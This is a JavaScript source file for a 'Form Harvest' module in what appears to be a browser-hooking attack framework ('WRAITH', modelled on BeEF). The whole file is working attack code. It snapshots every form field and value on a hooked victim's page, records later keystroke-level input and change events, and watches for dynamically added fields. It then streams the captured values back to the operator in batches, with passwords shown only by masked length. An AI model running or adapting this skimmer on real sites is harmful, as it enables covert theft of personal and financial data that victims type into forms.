// Form Harvest module -------------------------------------------------------
// MODERN gap-fill for BeEF's "form grab". BeEF snapshotted static forms; a
// 2026 page is mostly dynamic (frameworks, lazy sections, modal dialogs), so
// this module does two things:
//   1) a full snapshot of every field present at run time (forms, inputs,
//      selects, textareas — with label/type/value, passwords masked), and
//   2) a LIVE stream: every input/change event on the page afterwards, plus a
//      MutationObserver counting fields that appear later (modals, lazy
//      widgets). Values stream back in small batches so a slow victim doesn't
//      buffer a megabyte before the operator sees anything.
// The overlay modules' keystroke capture covers WRAITH's own fake dialogs;
// this covers the VICTIM'S REAL FORMS on whatever page the hook fired on.
module.exports = {
  id: 'forms',
  label: 'Form Harvest',
  blurb: 'real-page field snapshot + live value stream',
  kind: 'task',

  run: `
  function rep(o){ wraith.report(o); }
  function info(t){ rep({ kind:'info', text: t }); }
  var batch = [];
  var totalStreamed = 0;
  var MAX_ENTRIES = 300, MAX_MS = 180000;
  var started = Date.now();
  var fieldsAtStart = 0;
  var newFields = 0;
  var mo = null;

  function fieldLabel(el){
    if (el.id) { var l = document.querySelector('label[for="' + el.id + '"]'); if (l) return (l.textContent || '').trim().slice(0, 60); }
    var wrap = el.closest && el.closest('label');
    if (wrap) return (wrap.textContent || '').trim().slice(0, 60);
    return el.getAttribute('aria-label') || el.name || el.id || el.placeholder || '';
  }
  function fieldValue(el){
    var t = el.type;
    if (el.tagName === 'SELECT') {
      var o = el.selectedOptions && el.selectedOptions[0];
      return (o ? (o.textContent || o.value) : el.value) + ' (' + el.options.length + ' options)';
    }
    if (t === 'checkbox' || t === 'radio') return (el.checked ? 'ON' : 'off') + (el.value ? ' = ' + el.value : '');
    if (t === 'password') return el.value ? '•'.repeat(Math.min(el.value.length, 16)) + ' (password, ' + el.value.length + ' chars)' : '(empty)';
    if (t === 'file') return el.files && el.files.length ? el.files.length + ' file(s) selected' : '(no file)';
    var v = el.value || '';
    return v.length > 300 ? v.slice(0, 300) + '…' : v;
  }
  function fieldCtx(el){
    return (el.tagName.toLowerCase() || '?') + (el.type ? ':' + el.type : '') + ' "' + (fieldLabel(el) || '?') + '"';
  }
  function flush(){
    if (!batch.length) return;
    totalStreamed += batch.length;
    rep({ kind:'strip', title: 'Live values (' + batch.length + ' new)',
          items: batch.map(function(e){ return { k: e.v, ctx: e.c }; }) });
    batch = [];
  }

  // ---- 1) snapshot -----------------------------------------------------------
  (function(){
    var fields = document.querySelectorAll('input, select, textarea');
    fieldsAtStart = fields.length;
    var forms = document.querySelectorAll('form');
    var formRows = [];
    [].forEach.call(forms, function(f){
      formRows.push([f.id || f.name || '(unnamed)', f.getAttribute('method') || 'get', f.getAttribute('action') || '(current page)']);
    });
    if (formRows.length) rep({ kind:'table', title: 'Forms (' + formRows.length + ')', cols: ['id/name', 'method', 'action'], rows: formRows });

    var rows = [];
    [].forEach.call(fields, function(el){ rows.push([fieldCtx(el), fieldValue(el)]); });
    rep({ kind:'table', title: 'Fields at run time (' + rows.length + ')', cols: ['field', 'value'], rows: rows });
    if (!rows.length) info('no form fields on this page at run time — the live stream still catches fields added later');
  })();

  // ---- 2) live value stream ------------------------------------------------------
  function onEvent(e){
    if (wraith.aborted()) return;
    if (Date.now() - started > MAX_MS) return;
    var el = e.target;
    if (!el || el.tagName === 'BODY' || el.tagName === 'HTML') return;
    var tag = el.tagName;
    if (tag !== 'INPUT' && tag !== 'TEXTAREA' && tag !== 'SELECT') return;
    if (batch.length + totalStreamed >= MAX_ENTRIES) return;
    var type = el.type || '';
    if (type === 'hidden' || type === 'button' || type === 'submit' || type === 'reset' || type === 'file') return;
    var v = fieldValue(el);
    if (e.type === 'input' && !el.value) return;      // ignore keystrokes into still-empty fields
    batch.push({ c: fieldCtx(el), v: v, at: Date.now() });
    if (batch.length >= 10) flush();
  }
  document.addEventListener('input', onEvent, true);
  document.addEventListener('change', onEvent, true);

  // dynamic fields (modals, lazy widgets) — the modern half of form grab
  if (window.MutationObserver) {
    mo = new MutationObserver(function(muts){
      muts.forEach(function(m){
        [].forEach.call(m.addedNodes || [], function(n){
          if (n.nodeType !== 1 || !n.querySelectorAll) return;
          [].forEach.call(n.querySelectorAll('input, select, textarea'), function(a){
            newFields++;
            rep({ kind:'info', text: 'new field appeared: ' + fieldCtx(a) + (fieldLabel(a) ? ' — "' + fieldLabel(a) + '"' : '') });
          });
        });
      });
    });
    mo.observe(document.documentElement, { subtree: true, childList: true });
  }

  var timer = setInterval(function(){
    flush();
    if (wraith.aborted() || Date.now() - started > MAX_MS) {
      clearInterval(timer);
      if (mo) mo.disconnect();
      document.removeEventListener('input', onEvent, true);
      document.removeEventListener('change', onEvent, true);
      info('form harvest stopped: ' + newFields + ' field(s) appeared after run · ' + totalStreamed + ' value(s) streamed (cap ' + MAX_ENTRIES + ' / ' + (MAX_MS / 60000) + ' min)');
      wraith.done({ task: 'forms', fieldsAtStart: fieldsAtStart, newFields: newFields, streamed: totalStreamed });
    }
  }, 700);
  `
};
